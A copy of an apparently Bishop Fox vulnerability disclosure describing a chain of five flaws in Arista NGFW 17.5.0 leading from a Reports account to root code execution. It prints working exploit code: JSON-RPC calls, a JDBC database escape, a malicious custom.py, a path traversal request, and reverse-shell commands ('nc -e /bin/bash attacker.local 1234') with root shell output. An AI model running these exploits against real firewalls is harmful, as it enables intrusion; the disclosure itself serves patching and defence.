---
title: bishopfox-logo-grey
source: https://bishopfox.com/blog/another-look-at-arista-next-generation-firewall
source_host: bishopfox.com
clip_date: 2026-12-09T08:49:52+08:00
trace_id: 96025569-ef4c-4993-ae4e-b7221b0484e8
content_hash: 379c9c33d669ba6511a9ae896cb70f5f125ec7094cd29494fbd2d17f37aa429f
status: synced
tags:
  - 漏洞分析
  - 风控对抗
series: null
feed_source: Bishop Fox
ai_summary: 仅拥有 Reports 应用低权限账号的用户，可借助五个漏洞的串联利用，在 Arista NGFW 17.5.0 上取得 `root` 权限并远程执行任意代码；厂商已在 17.5.1 中完成修复。
ai_summary_style: key-points
images_status:
  total: 2
  succeeded: 2
  failed_urls: []
notion_page_id: 43175244-d011-814e-8b2c-f53b2797ed44
ioc:
  cves:
    - CVE-2026-136812
    - CVE-2026-136813
    - CVE-2026-136814
    - CVE-2026-136815
    - CVE-2026-136816
    - CVE-2026-25621
  cwes: []
  hashes: []
  domains: []
  tools: []
  techniques: []
---

> 💡 **AI 总结（key-points）**
>
> 仅拥有 Reports 应用低权限账号的用户，可借助五个漏洞的串联利用，在 Arista NGFW 17.5.0 上取得 `root` 权限并远程执行任意代码；厂商已在 17.5.1 中完成修复。
> 
> - **漏洞组合：** 依次是 Reports 的 RPC 暴露、Captive Portal 路径穿越、DaemonManager 任意命令执行和 SSRF，以及针对旧导入校验补丁的绕过。
> - **数据库越权：** `getEventsResultSet` 返回的 `ResultSetReader` 暴露了 `getConnection()`，使 Reports 用户能以 `postgres` 超级用户执行 SQL，再通过 `COPY ... TO PROGRAM` 将命令执行能力提升为代码执行。
> - **DaemonManager 滥用：** 用户可依次调用 `incrementUsageCount`、`setExtraRestartCommand`、`enableRequestMonitoring`，让监控线程在每次检查时执行 `extraRestartCommand`；默认 5 秒触发一次，并可直接作为盲 SSRF 利用。
> - **路径穿越到 root：** 向 `/capture/handler.py/custom_handler?APPID=<两位数字>/../../..` 发送请求，可暴力猜解两位数字，并命中已有的 `custom_<APPID>` 目录，从而把写入 `/dev/shm/custom.py` 的文件作为 Web 用户导入执行，再借本地 RPC 认证绕过提权。
> - **防护建议：** 将系统升级到 17.5.1 及以上；仅允许受信管理网段访问 Web UI；在打补丁前把能访问 Reports 的账号按特权账号处理。

> ##### TL;DR
> 
> Bishop Fox discovered five vulnerabilities in Arista Next Generation Firewall (NGFW) version 17.5.0 that, once chained together, allow a low-privileged user of the built-in Reports application to gain remote code execution as `root` on the appliance. The vendor released an updated version (17.5.1) that addresses all of the reported vulnerabilities. Organizations should upgrade to this version.

## Summary

[Last year](https://bishopfox.com/blog/arista-nextgen-firewall-xss-to-rce-chain), the Bishop Fox Threat Enablement & Analysis team started looking into Arista Next Generation Firewall following a public security advisory from Arista covering three high-severity vulnerabilities. Our analysis of those vulnerabilities revealed an incomplete patch, which led to a [deep dive into the product](https://bishopfox.com/blog/arista-nextgen-firewall-version-17-4-advisory) and resulted in six new vulnerabilities being disclosed to Arista. A year later, we're back at it with a combination of five new vulnerabilities that, when chained together, allow a low-privileged user of the built-in Reports application to gain full control of the appliance as the `root` user. Arista published an advisory on 12/08/2026 covering the vulnerabilities:

-   CVE-2026-136812 allows remote code execution as the `postgres` user through an overly permissive RPC mechanism
-   CVE-2026-136813 is an arbitrary code execution vulnerability as the `root` user
-   CVE-2026-136816 is a server-side request forgery (SSRF) vulnerability that can be triggered by a logged-in administrator in the web UI
-   CVE-2026-136815 is a path traversal in the legacy captive portal custom handler code
-   CVE-2026-136814 is a bypass for the patch of CVE-2026-25621, an insecure input validation issue in the Reports application's import feature

All of these vulnerabilities have been patched in version 17.5.1, which was released on 11/11/2026. This blog post covers the first four vulnerabilities.

## High-Level Overview of the Next Generation Firewall Architecture

Arista NGFW (formerly Untangle NGFW) has multiple components, the main one being a Java web application serving API endpoints and a web UI for multiple features, such as the administration panel, the captive portal, and the Reports application. Communication between the frontend and the backend relies on a JSON-RPC API built on the Jabsorb framework, which is how many of the backend's features are exposed to the frontend. These interfaces were historically exposed to API callers through the [UvmContext](https://github.com/untangle/ngfw_src/blob/6ca3b5760fe7144469018d52cc38ce7b9ab4ff7f/uvm/api/com/untangle/uvm/UvmContext.java) class, which was registered in Jabsorb so it could be reached via the JSON-RPC API.

Last year, we reported vulnerabilities related to this RPC mechanism, mainly caused by features being exposed, in unintended ways, to the frontend and to potential attackers. Most of the application's attack surface lies in how an attacker can reach specific RPC interfaces to perform dangerous actions that can lead to arbitrary code execution, arbitrary file uploads, and so on. This led to a change in the code base that introduced the [SafeUvmContext](https://github.com/untangle/ngfw_src/blob/6ca3b5760fe7144469018d52cc38ce7b9ab4ff7f/uvm/api/com/untangle/uvm/SafeUvmContext.java) class, which restricts the interfaces exposed to API callers.

## Back to the Start

After our initial analysis of the application last year, and after submitting our first vulnerability disclosure report to Arista, we realized that the source code of Untangle NGFW (now Arista NGFW) is [actually open source](https://github.com/untangle/ngfw_src). This was not a huge breakthrough, since decompiling Java and Python bytecode is fairly easy in 2026, but it was still a nice quality-of-life improvement for source code analysis.

[Reading through past commits](https://github.com/untangle/ngfw_src/commits/master), it was clear to us that a lot of security fixes and hardening work is continuously being done on the product. Whether this comes from internal security work or external vulnerability reports is unknown, but it is still a good indicator that Arista is actively working on improving the security of NGFW. The main example is that, when we looked at the product a year ago, the code base was full of vulnerable command injection sinks. Since then, these have mostly been addressed via a major rework of how delegated command execution happens under the hood, making it more resilient to common command injection patterns.

This is precisely where we started our research: gaps in the calls to `ExecManagerImpl.exec()` that could lead to authenticated arbitrary command execution. We initially found a few instances of such a vulnerability in the [`DaemonManagerImpl class`](https://github.com/untangle/ngfw_src/blob/3c5e8e2da0fe159bdee467cab60727229180c13f/uvm/impl/com/untangle/uvm/DaemonManagerImpl.java):

```typescript
/** 
* Return status from systemctl in machine readable format 
* 
* @param daemonName 
*        The daemon name 
* @return String of systemctl status. 
*/ 
public String getStatus(String daemonName) 
{ 
    return execDaemonControlSafe(daemonName, "show", false); 
} 
...omitted for brevity... 
/** 
 * Executes daemon control command using execOutput() which is safer but the 
 * execManager can only run one at at time. If the daemon name is provided, 
 * we exec systemctl passing the command and the daemonName. If daemonName 
 * is null, we simply exec the command as provided. 
 * 
 * @param daemonName 
 *        The daemon name 
 * @param command 
 *        The systemctl command to execute, such as start, stop, restart, 
 *        etc. or the raw command to execute if daemonName is null 
 * @param log 
 *        If true, log output. 
 * @return String of command output. 
 */ 
private String execDaemonControlSafe(String daemonName, String command, boolean log) 
{ 
    String cmd = (daemonName == null ? command : "systemctl " + command + " " + daemonName); 
    String output = UvmContextFactory.context().execManager().execOutput(cmd); 
    if(log){ 
        try { 
            String lines[] = output.split("\\r?\\n"); 
            for (String line : lines) 
                logger.info(cmd + ": " + line); 
        } catch (Exception exn) { 
        } 
    } 
    return output; 
} 
...omitted for brevity...
```

As shown above, in this specific case, the public `getStatus` method of the `DaemonManagerImpl` class used the user-supplied `daemonName` input to build a shell command executed by `ExecManagerImpl.execOutput()`. This call would end up in `ExecManagerImpl.exec()`, which, at the time of that commit, did not filter backtick characters:

```typescript
...omitted for brevity... 
public synchronized ExecManagerResult exec(String cmd, boolean rateLimit, boolean safe, boolean logEnabled) 
{ 
 
    if (in == null | out == null || proc == null) { 
        initDaemon(); 
    } 
 
    cmd = cmd.replace("\n", ""); 
    cmd = cmd.replace("\r", ""); 
 
    if (cmd.contains(";") || cmd.contains("&&") || cmd.contains("|") || cmd.contains(">") || cmd.contains("$(")) { 
        if(safe){ 
            logger.log(this.level, "Suspicious command (" + cmd + "), blocked"); 
            return new ExecManagerResult(); 
        }else{ 
            logger.log(this.level, "Suspicious command (" + cmd + "), allowing"); 
        } 
    } 
    ...omitted for brevity... 
}
```

Since the `DaemonManager` class was exposed through the `admin` JSON-RPC interface, any of its public methods (such as `getStatus`) could be called via JSON-RPC. A logged-in administrator could trigger arbitrary command execution by running the following JavaScript code in their browser:

```
rpc.UvmContext.daemonManager().getStatus('sshd `nc -e /bin/bash attacker.com 1234`'); 
```

However, after sitting on this finding for a few weeks due to other priorities, we realized that [Arista had fixed this issue and a few others](https://github.com/untangle/ngfw_src/commit/79fcd154750391100074ff3afc230ffb18bd5ca9) by the time we returned to this research project.

Many updates had been made to the code to ensure that features of the application that shell out to external commands do so through the safer implementation, which isn't prone to command injection. Once we realized this, we went back to the drawing board, starting again with the `DaemonManagerImpl` class.

## CVE-2026-136813 and CVE-2026-136816: Arbitrary Code Execution and SSRF in DaemonManager

As already mentioned, the `DaemonManagerImpl` class was exposed through the `DaemonManager` JSON-RPC interface via the `SafeUvmContext` class. The `DaemonManager` interface provides features to start, stop, reload, and monitor Linux systemd units. This looked like an interesting target to investigate, especially given our previous finding that was ultimately patched before we had time to report it.

Looking for bypasses of the fix in the updated code, we realized that although command injection was a no-go, there was still a way to force the `DaemonManager` to run arbitrary commands. `DaemonManagerImpl` kept an inventory of the daemons it managed in a local hash map called `daemonHashMap`:

```java
/** 
* Holds the details of a daemon that is controlled and monitored by the 
* daemon manager. 
*/ 
class DaemonObject 
{ 
    /** 
    * Constructor 
    *  
    * @param daemonName 
    *        The daemon name 
    */ 
    DaemonObject(String daemonName) 
    { 
        this.daemonName = daemonName; 
    } 
 
    String daemonName = null; 
    int usageCount = 0; 
    MonitorType monitorType = MonitorType.DISABLED; 
    String transmitString = null; 
    String searchString = null; 
    String extraRestartCommand = null; 
    long extraRestartDelay = 0; 
    long monitorInterval = 0; 
    long lastCheck = 0; 
    String hostString = null; 
    int hostPort = 0; 
} 
 
/** 
* Stores a map from the daemon name to daemon object which holds the 
* current usage count along with monitoring details. 
*/ 
private ConcurrentHashMap<String, DaemonObject> daemonHashMap = new ConcurrentHashMap<>();
```

The `DaemonManager` has a built-in monitoring system that runs in a dedicated thread and monitors the health of registered daemons (daemons that have an entry in `daemonHashMap`). The manager supports three monitoring types:

-   `MonitorType.REQUEST`: connects via TCP to a predefined host and port to check whether the daemon is still running and restarts it if an error occurs during the check.
-   `MonitorType.DAEMON`: shells out to `pgrep` to count the number of processes named `DaemonObject.daemonName` and restarts the daemon if the count is 0.
-   `MonitorType.DISABLED`: no monitoring; this is the default for newly registered daemons.

The two active checks are implemented in `handleRequestCheck` and `handleDaemonCheck`, respectively. After reviewing the code, `handleRequestCheck` was the most promising method to explore:

```typescript
/** 
    * Handles checking the status of daemons that have request monitoring 
    * enabled, and restarting if the daemon is not responding as expected. 
    *  
    * @param object 
    *        The DaemonObject to check 
    */ 
private void handleRequestCheck(DaemonObject object) 
{ 
    synchronized (object) { 
        ...omitted for brevity... 
        boolean restart = false; 
        ...omitted for brevity... 
         
        try { 
            InetSocketAddress address = new InetSocketAddress(object.hostString, object.hostPort); 
            socket = new Socket(); 
            socket.connect(address, 1000); 
            socket.setSoTimeout(1000); 
            txstream = new DataOutputStream(socket.getOutputStream()); 
            rxstream = new DataInputStream(socket.getInputStream()); 
            txstream.writeBytes(object.transmitString); 
            txcount = txstream.size(); 
            rxcount = rxstream.read(buffer); 
        }catch (Exception exn) { 
            ...omitted for brevity... 
            restart = true; 
        } finally { 
            ...omitted for brevity... 
        } 
 
        // if no exceptions then we check the response for the search string 
        if (restart == false) { 
            String haystack = new String(buffer, 0, rxcount); 
            if (haystack.contains(object.searchString) == false) restart = true; 
        } 
 
        // if restart is we can just return 
        if (restart == false) return; 
 
        logger.warn("Restarting failed daemon: " + object.daemonName); 
        execDaemonControlSafe(object.daemonName, "restart"); 
 
        if (object.extraRestartCommand != null) { 
            try { 
                object.wait(object.extraRestartDelay); 
            } catch (Exception exn) { 
            } 
            execDaemonControlSafe(null, object.extraRestartCommand); 
        } 
    } 
}
```

At this point, things started to look clearer. The `handleRequestCheck` method connects to the host and port defined in the `DaemonObject`, writes the `transmitString` value to the socket, and expects a response containing the `searchString` value. If an error occurred during the connection, or if the `searchString` value was not found in the response from the remote service, the daemon would be restarted through a call to `execDaemonControlSafe(object.daemonName, "restart")`. However, if the `extraRestartCommand` attribute of the `DaemonObject` was set, the manager would also call `execDaemonControlSafe(null, object.extraRestartCommand)`. Looking at `execDaemonControlSafe`, this meant that if we could control the `extraRestartCommand` value, we could force the manager to execute arbitrary commands on the system:

```typescript
private void execDaemonControlSafe(String daemonName, String command){ 
        execDaemonControlSafe(daemonName, command, true); 
    } 
...omitted for brevity... 
private String execDaemonControlSafe(String daemonName, String command, boolean log) 
{ 
    String cmd = (daemonName == null ? command : "systemctl " + command + " " + daemonName); 
    String output = UvmContextFactory.context().execManager().execOutput(cmd); 
    if(log){ 
        ...omitted for brevity... 
    } 
    return output; 
} 
```

Going back to the list of public methods in `DaemonManagerImpl`, we found exactly what we needed:

-   `public void incrementUsageCount(String daemonName)`: registers a new daemon in the hash map, using `daemonName` as the key, if it doesn't already exist, and sets its `monitorType` to `MonitorType.DISABLED`.
-   `public void setExtraRestartCommand(String daemonName, String extraRestartCommand, long extraRestartDelay)`: sets the `extraRestartCommand` value of the `DaemonObject` matching `daemonName` in the hash map.
-   `public boolean enableRequestMonitoring(String daemonName, long secondInterval, String hostString, int hostPort, String transmitString, String searchString)`: enables `REQUEST` monitoring and sets the host, port, transmit string, and search string used by the monitoring thread.

By chaining these three calls, one could instantiate a new `DaemonObject`, set its restart command to an arbitrary command, and trigger periodic code execution by enabling request monitoring for the newly created daemon. Here is a concrete example of the exploit, which a logged-in administrator could trigger from the JavaScript console of their web browser:

```javascript
rpc.UvmContext.daemonManager().incrementUsageCount('man-db'); 
rpc.UvmContext.daemonManager().setExtraRestartCommand( 
    'man-db', 'nc -e /bin/bash attacker.local 1234', 2 
); 
rpc.UvmContext.daemonManager().enableRequestMonitoring( 
    'man-db', 2, 'attacker.local', 1233, 'test', 'hello' 
); 
```

As long as the request to `attacker.local:1233` fails, or the service at that address doesn't return data containing `hello`, the command set by the `setExtraRestartCommand` call executes at every check interval (5 seconds by default):

```
$ ncat -klvp 1234 
Ncat: Listening on 0.0.0.0:1234 
Ncat: Connection from ngfw.local:4846. 
id 
uid=0(root) gid=0(root) groups=0(root) 
uname -a 
Linux arista-ngfw-17-5-0.home.lan 5.10.0-27-untangle-amd64 #1 SMP Debian 5.10.205-2+untangle3bullseye (2024-05-21) x86_64 GNU/Linux 
```

As shown above, this gave us remote code execution as `root` on the appliance. The same code can also be abused as a blind SSRF, since an attacker essentially controls the host, port, and data transmitted over the network by the `handleRequestCheck` method. Some restrictions apply (only UTF-16 content can be sent), but our local testing demonstrated that text-based protocols like HTTP work properly. Exploiting the SSRF is left as an exercise for the reader.

## CVE-2026-136812: Overly Permissive RPC Mechanism

Our newly found remote code execution was interesting, but it required administrator permissions on the NGFW web interface, which reduced its overall impact. Without a 1-click trigger mechanism, the vulnerability by itself was not very appealing to us. We wanted to chain it with either an authentication bypass or another vulnerability that could be exploited with lower privileges.

After reviewing the authentication flow and not finding anything worth investigating, we started looking at other default components of NGFW. After a fresh install, a few applications (that's what they're called) are installed on the appliance and exposed through the web UI.

Reports and Captive Portal are two of them. Reports is a read-only dashboard application (or at least it was supposed to be; more on that in a moment) showing various graphs and metrics captured by the firewall. The Captive Portal application is typically used for Wi-Fi networks and can be set up with multiple authentication backends to force users to authenticate before reaching the internet from a WLAN.

The Captive Portal application was subject to [multiple vulnerabilities](https://bishopfox.com/blog/arista-nextgen-firewall-xss-to-rce-chain) last year, which is what led to our initial interest in Arista NGFW. We had a few leads in its handler code, but those required other vulnerabilities to be actionable, so we did not push further at the time.

The Reports application, however, was not something we had spent much time on, and it was time to remedy that. It was an interesting target because NGFW administrators can create dedicated low-privileged user accounts that can only connect to this application (and not to the administration interface). Like the administration features, the Reports application has its own JSON-RPC endpoint, served at `/reports/JSON-RPC`. However, this RPC interface did not expose the `SafeUvmContext`, which considerably reduced the attack surface:

```typescript
public void init() 
{ 
    threadRequest = (InheritableThreadLocal<HttpServletRequest>)getServletContext().getAttribute("threadRequest"); 
    if (null == threadRequest) { 
        logger.warn("could not get threadRequest"); 
    } 
 
    bridge = new JSONRPCBridge(); 
    callback = new UtCallbackController( bridge ); 
    bridge.setCallbackController( callback ); 
 
    try { 
        ServletUtils.getInstance().registerSerializers(bridge); 
    } catch (Exception e) { 
        logger.warn( "Unable to register serializers", e ); 
    } 
 
    ReportsContext rc = ReportsContextImpl.makeReportsContext(); 
    bridge.registerObject("ReportsContext", rc, ReportsContext.class); 
} 
```

As seen here, the only object exposed through the JSON-RPC interface was the `ReportsContext`. Looking at this class, we noticed that it exposed only three managers:

-   `SkinManager`
-   `LanguageManager`
-   `ReportsManager`

Going through the git commit history, we noticed that `SkinManager` had potentially been vulnerable to arbitrary file uploads in the past. However, by the time we looked at the code, all the dangerous public methods threw exceptions, essentially stating that the feature no longer existed.

The `LanguageManager` did not contain anything interesting in our eyes, so we focused our efforts on the backbone of the Reports application: the `ReportsManager` interface and its implementation, `ReportsManagerImpl`. Going through the public methods again revealed an interesting fact: some of them returned a complex type, `ResultSetReader`, instead of basic JSON-serializable data:

```java
/** 
* Return result set reader for an EVENT_LIST report. 
* 
* @param entry 
*  ReportEntry object. 
* @param extraConditions 
*  Additional SQL conditions. 
* @param limit 
*  Maximum number of records to return. 
* @return 
*  ResultSetReader for the query. 
*/ 
public ResultSetReader getEventsResultSet(final ReportEntry entry, final SqlCondition[] extraConditions, final int limit) 
{ 
    if (entry == null) { 
        logger.warn("Invalid arguments"); 
        return null; 
    } 
    return getEventsForDateRangeResultSet( entry, extraConditions, limit, null, null ); 
} 
```

Methods such as `getEventsResultSet`, shown above, are routinely called by the frontend JavaScript code to populate the dashboards displayed by the Reports application. Things became interesting when we looked at what `ResultSetReader` exposed:

```java
import java.sql.Connection; 
...omitted for brevity... 
 
public class ResultSetReader implements Runnable 
{ 
    private static final Logger logger = LogManager.getLogger(ResultSetReader.class); 
 
    private static final int MAX_RESULTS = 500000; 
 
    private ResultSet resultSet; 
    private Connection connection; 
    private Statement statement; 
    private final Thread thread; 
    ...omitted for brevity... 
 
    /** 
     * Return the connection 
     * 
     * @return 
     *  Connection object. 
     */ 
    public Connection getConnection() 
    { 
        return this.connection; 
    } 
    ...omitted for brevity... 
} 
```

The astute reader will see where this is going. By calling methods like `getEventsResultSet` via JSON-RPC, the caller receives an instance of `ResultSetReader` as the return value, which exposes a very interesting object: its JDBC connection to the underlying database.

Although the `connection` attribute itself was private, the `ResultSetReader` class had a handy `getConnection` getter that exposed it to us. Fairly convenient, if you ask us. What's the issue? This connection object gave us direct access to execute arbitrary SQL queries on the underlying PostgreSQL database as the `postgres` user.

If you're somewhat familiar with PostgreSQL, you'll know that such access can be turned into arbitrary code execution through queries like `COPY (SELECT '') TO PROGRAM '<command here>';`. This works because the `postgres` user is a database superuser by default. There are [more convoluted ways](https://blog.lexfo.fr/drupal-postgresql-sqli-to-rce.html) to achieve code execution through SQL queries with administrator-like access to the database, but they were overkill for our use case.

To demonstrate the issue, we built the following JavaScript exploit, which reads `/etc/passwd` and prints its content to the JavaScript console:

```javascript
// Obtain the restricted Reports manager. 
var manager = rpc.ReportsContext.reportsManager(); 
// Use any configured EVENT_LIST report to obtain a live ResultSetReader. 
var entry = manager.getReportEntries().list.find(function (e) { 
    return e.type === 'EVENT_LIST' && e.uniqueId; 
}); 
var reader = manager.getEventsResultSet(entry, [], 1); 
// Escape from ResultSetReader to the underlying JDBC connection. 
var connection = reader.getConnection(); 
var statement = connection.createStatement(); 
// Execute arbitrary SQL through the PostgreSQL JDBC connection. 
statement.execute("SELECT pg_read_file('/etc/passwd')"); 
var resultSet = statement.getResultSet(); 
resultSet.next(); 
console.log(resultSet.getString(1)); 
resultSet.close(); 
statement.close(); 
reader.closeConnection(); 
```

Output:

```ruby
root:x:0:0:root:/root:/bin/zsh 
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin 
bin:x:2:2:bin:/bin:/usr/sbin/nologin 
sys:x:3:3:sys:/dev:/usr/sbin/nologin 
sync:x:4:65534:sync:/bin:/bin/sync 
games:x:5:60:games:/usr/games:/usr/sbin/nologin 
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin 
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin 
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin 
...omitted for brevity... 
```

With such access, we could read and write files on the file system and execute arbitrary commands as the `postgres` system user. Our first reflex was to chain this vulnerability with the one we found in `DaemonManager`, as we had noticed that JSON-RPC authentication on the admin endpoint could be bypassed by local processes. However, the authentication handler contained a check that verified the UID and GID of the system user making the request. The only authorized user was the one running the Java process that serves the web UI, and `postgres` was not in the right group.

This ultimately led us to search for another vulnerability that would allow us to elevate our privileges from `postgres` to a user with the right permissions.

## CVE-2026-136815: Path Traversal in Captive Portal

As mentioned above, we had found potentially vulnerable code in the Captive Portal handler last year but had no way to actually exploit it at the time, because doing so required an arbitrary file upload.

The issue was in the following code:

```python
#------------------------------------------------------------------------- 
# handler for custom.py integration which dynamically loads the custom.py 
# script and calls the handler function passing the apache request object, 
# full path to the custom files, and the appid. 
 
def custom_handler(req): 
 
    # first we need to extract the args so we can find the appid 
    args = _split_args(req.args); 
 
    # make sure we have a valid appid 
    if (not 'APPID' in args): 
        raise Exception("The appid argument was not passed to custom_hander") 
 
    # construct the absolute and relative paths to the custom files 
    rawpath = req.filename[:req.filename.rindex('/')] + "/custom_" + str(args['APPID']) + "/" 
    webpath = "/capture/custom_" + str(args['APPID']) + "/" 
 
    # import the custom.py 
    cust = _import_file(rawpath + "custom") 
    if not cust: 
        raise Exception("Unable to locate or import custom.py") 
 
    # get a reference to the handler function 
    func = getattr(cust,"handler") 
    if not func: 
        raise Exception("Unable to locate handler function in custom.py") 
    if not hasattr(func,'__call__'): 
        raise Exception("The handler in custom.py is not a callable function") 
 
    # call the handler and return anything we get back 
    page = func(req,rawpath,webpath,str(args['APPID'])) 
    return(page) 
 
#----------------------------------------------------------------------------- 
def _import_file(filename): 
    (path, name) = os.path.split(filename) 
    (name, ext) = os.path.splitext(name) 
    (file, filename, data) = imp.find_module(name, [path]) 
    return imp.load_module(name, file, filename, data) 
```

The `custom_handler` function can be reached through the Captive Portal handler with a request to `/capture/handler.py/custom_handler`. Its purpose is to display a customized login page for the Captive Portal. This seems to be an artifact of the old Untangle NGFW code, as Arista NGFW no longer lets users configure a custom captive portal page. A custom captive portal is essentially a small Python script, `custom.py`, containing a handler function that takes four arguments: `req`, `rawpath`, `webpath`, and `appid`. The `custom_handler` function dynamically imports that Python file into the current process as a module and calls its `handler` function with the proper arguments.

This is relevant to us because, if we can control the content of the loaded Python file, we get arbitrary code execution as the user running the web application, and can thus bypass the local JSON-RPC authentication check we discussed earlier.

Readers will notice that the `APPID` URL query parameter in `custom_handler` is vulnerable to path traversal. However, since `custom_handler` loads code from a directory prefixed with `custom_`, an existing `custom_` directory needed to be present for our attack to work. Luckily for us, the Java application creates one during its bootstrap process:

```typescript
protected void preStart(boolean isPermanentTransition) 
{ 
    String customPath = (System.getProperty("uvm.web.dir") + "/capture/custom_" + getAppSettings().getId().toString()); 
    ...omitted for brevity... 
    UvmContextFactory.context().execManager().exec(CAPTURE_CUSTOM_CREATE_SCRIPT + " " + customPath); 
} 
```

The only missing piece was identifying the correct `APPID` value so the path would resolve through an existing directory. After analyzing multiple lab instances, we observed that although the `APPID` value changed between instances, it was always a two-digit number, which meant we could brute-force it.

Ultimately, combined with our RCE as `postgres`, we were able to write a malicious `custom.py` file to `/dev/shm` that looked like this:

```css
from uvm import Uvm 
 
def handler(req, rawpath, webpath, appid): 
    ctx = Uvm().getUvmContext(hostname='localhost') 
    dm = ctx.daemonManager() 
    dm.incrementUsageCount('man-db') 
    dm.setExtraRestartCommand('man-db', 'nc -e /bin/bash attacker.local 1234', 5) 
    dm.enableRequestMonitoring('man-db', 5, 'attacker.local', 1233, 'test', 'hello') 
```

This is the same exploit we used in JavaScript for the `DaemonManager` vulnerability, this time delivered through the conveniently installed `uvm` Python package. Since the request is local and comes from an allowed user, we are automatically authenticated as an administrator.

The full request looks like this:

```
GET /capture/handler.py/custom_handler?APPID=20/../../../../../../dev/shm HTTP/1.1 
Host: ngfw.local 
```

With the correct `APPID`, the Captive Portal loaded the file we had written as `postgres` and ran it under the web application account.

## Chaining It All Together

With these vulnerabilities in hand, we showed that the combination of an insecure RPC mechanism, a path traversal, and an arbitrary command execution allowed a low-privileged Reports user to gain full access to the appliance as the `root` user:

```scala
$ uv run reports_rce.py \ 
    --command 'nc -e /bin/bash attacker.local 1234' \ 
    ngfw.local \ 
    bob@localhost \ 
    superbob 
[*] Logging in as 'bob@localhost' (realm=Reports) ... 
[+] Session established. 
[*] Writing custom handler to /dev/shm/custom.py ... 
[+] Large object created with OID 98687. 
custom handler: 100%|███████████████████| 342/342 [00:01<00:00, 314B/s] 
[+] Large object 98687 exported to /dev/shm/custom.py. 
[*] Attempting to trigger handler: GET <a href="https://ngfw.local/capture/handler.py/custom_handler?APPID=0/../../../../../../dev/shm " class="redactor-autoparser-object">https://ngfw.local/capture/han...</a>;
[!] Response: 500 
...omitted for brevity... 
[*] Attempting to trigger handler: GET <a href="https://ngfw.local/capture/handler.py/custom_handler?APPID=25/../../../../../../dev/shm " class="redactor-autoparser-object">https://ngfw.local/capture/han...</a>;
[+] Exploit completed 
 
 
$ ncat -klvp 1234 
Ncat: Version 7.991 ( <a href="https://nmap.org/ncat" class="redactor-autoparser-object">https://nmap.org/ncat</a> ) 
Ncat: Listening on [::]:1234 
Ncat: Listening on 0.0.0.0:1234 
Ncat: Connection from ngfw.local:5546. 
id 
uid=0(root) gid=0(root) groups=0(root) 
uname -a 
Linux arista.home.lan 5.10.0-27-untangle-amd64 #1 SMP Debian 5.10.205-2+untangle3bullseye (2024-05-21) x86_64 GNU/Linux 
```

To recap, the exploit performs the following steps:

1.  **Authenticate as a Reports user.** The attacker logs in to the Reports application with a low-privileged account that has no access to the administration interface.
2.  **Escape to** **the database (overly permissive RPC).** Using the Reports JSON-RPC endpoint, the exploit retrieves a `ResultSetReader` object, calls `getConnection()` on it, and obtains a live JDBC connection to PostgreSQL as the `postgres` superuser.
3.  **Drop a payload on** **disk****.** Through that connection, the exploit creates a PostgreSQL large object containing the malicious `custom.py` and exports it to `/dev/shm/custom.py`, which is world-readable and writable by `postgres`.
4.  **Load the payload as the web application user (path traversal).** The exploit sends requests to the Captive Portal `custom_handler`, brute-forcing the two-digit `APPID` until the traversal resolves through the existing `custom_<APPID>` directory and the handler imports `/dev/shm/custom.py`. The payload now runs as the user serving the web UI, which is trusted by the local JSON-RPC authentication check.
5.  **Escalate to root (****DaemonManager****).** The payload registers a fake daemon, sets its extra restart command to the attacker's command, and enables request monitoring against an endpoint that will never answer as expected. The monitoring thread then executes the command as `root` a at every check interval.

The result is a reverse shell as `root`, obtained from an account that was only ever meant to view graphs.

## Conclusion

This research is a good illustration of how individually limited issues can add up to a more impactful compromise. On its own, the `DaemonManager` flaw required administrator access; the database access exposed to Reports users was confined to the `postgres` account; and the Captive Portal path traversal required an attacker-controlled file on disk to be useful. Chained together, they let a user who was only supposed to read dashboards take full control of the firewall.

It is also a reminder that hardening efforts tend to move vulnerabilities rather than eliminate them. Arista has clearly invested in reducing the attack surface of NGFW over the past year: command injection sinks were reworked, and `SafeUvmContext` now restricts what the administration JSON-RPC endpoint exposes. However, the underlying design remains risky. Exposing Java objects over JSON-RPC means that every public method of every reachable object, and of every object those methods return, becomes part of the attack surface. A single getter returning a database connection was enough to turn a read-only application into a foothold on the appliance. Likewise, legacy code paths such as the custom captive portal handler, no longer reachable through the product's configuration, can still be reachable over the network and remain a liability until they are removed.

We recommend that organizations running Arista NGFW:

-   Upgrade to version 17.5.1 or later, which addresses all of the vulnerabilities described in this post.
-   Restrict access to the web UI, including the Reports application, to trusted management networks only.
-   Review the accounts that have access to the Reports application, and treat them as privileged until the appliance is patched.

All of these issues were reported to Arista and are fixed in version 17.5.1.

![Ronan](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/ab0dc1f1d6859686.jpg)

![](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/09/a10729e6ade629c7.svg)

Subscribe to our blog

Be first to learn about latest tools, advisories, and findings.
